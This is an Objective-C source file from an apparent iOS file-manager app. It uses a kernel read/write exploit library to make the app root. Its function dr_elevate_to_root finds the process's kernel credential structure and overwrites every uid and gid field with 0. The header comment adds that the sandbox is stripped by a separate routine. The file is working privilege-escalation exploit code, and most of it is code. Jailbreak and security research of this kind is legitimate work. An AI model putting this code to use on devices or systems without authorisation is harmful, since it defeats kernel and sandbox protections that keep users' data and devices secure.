//
//  root.m
//  DiskR/W
//
//  Turns the app into uid 0 by rewriting the posix credential that the kernel
//  keeps for our process. The sandbox itself is removed separately by
//  patch_sandbox_ext(); together they make the file manager behave like Filza
//  (read/write almost everywhere, except the sealed system volume).
//

#import "root.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"
#import "../kexploit/offsets.h"

#include <stdint.h>

//
// struct ucred layout used by XNU (both the classic LIST_ENTRY form and the
// newer cr_rw form keep the posix credential at the same offset):
//
//   0x00  cr_rw / cr_link.next
//   0x08  cr_unused / cr_link.prev
//   0x10  cr_ref
//   0x18  cr_uid          <- patch
//   0x1c  cr_ruid         <- patch
//   0x20  cr_svuid        <- patch
//   0x24  cr_ngroups (u16)
//   0x26  padding
//   0x28  cr_groups[NGROUPS] (NGROUPS = 16)
//   0x68  cr_rgid         <- patch
//   0x6c  cr_svgid        <- patch
//   0x70  cr_gmuid        <- patch
//   0x74  cr_flags
//   0x78  cr_label        (matches off_ucred_cr_label on 17.x/18.x/26.x)
//
#define DR_UCRED_CR_UID    0x18
#define DR_UCRED_CR_RUID   0x1c
#define DR_UCRED_CR_SVUID  0x20
#define DR_UCRED_CR_NGROUPS 0x24
#define DR_UCRED_CR_GROUPS 0x28
#define DR_UCRED_CR_RGID   0x68
#define DR_UCRED_CR_SVGID  0x6c
#define DR_UCRED_CR_GMUID  0x70

int dr_elevate_to_root(void) {
    uint64_t proc = proc_self();
    if (!is_kaddr_valid(proc)) return -1;

    uint64_t proc_ro = kread_ptr(proc + off_proc_p_proc_ro);
    if (!is_kaddr_valid(proc_ro)) return -2;

    uint64_t ucred = kread_ptr(proc_ro + off_proc_ro_p_ucred);
    if (!is_kaddr_valid(ucred)) return -3;

    // Sanity check: cr_label must be a kernel pointer. If it is not, the
    // ucred offset is wrong for this kernel and we must not write blindly.
    uint64_t label = kread_ptr(ucred + off_ucred_cr_label);
    if (!is_kaddr_valid(label)) return -4;

    kwrite32(ucred + DR_UCRED_CR_UID,    0); // effective uid  = root
    kwrite32(ucred + DR_UCRED_CR_RUID,   0); // real uid       = root
    kwrite32(ucred + DR_UCRED_CR_SVUID,  0); // saved uid      = root
    kwrite16(ucred + DR_UCRED_CR_NGROUPS, 1);
    kwrite32(ucred + DR_UCRED_CR_GROUPS, 0); // primary gid    = wheel
    kwrite32(ucred + DR_UCRED_CR_RGID,   0);
    kwrite32(ucred + DR_UCRED_CR_SVGID,  0);
    kwrite32(ucred + DR_UCRED_CR_GMUID,  0);

    return 0;
}
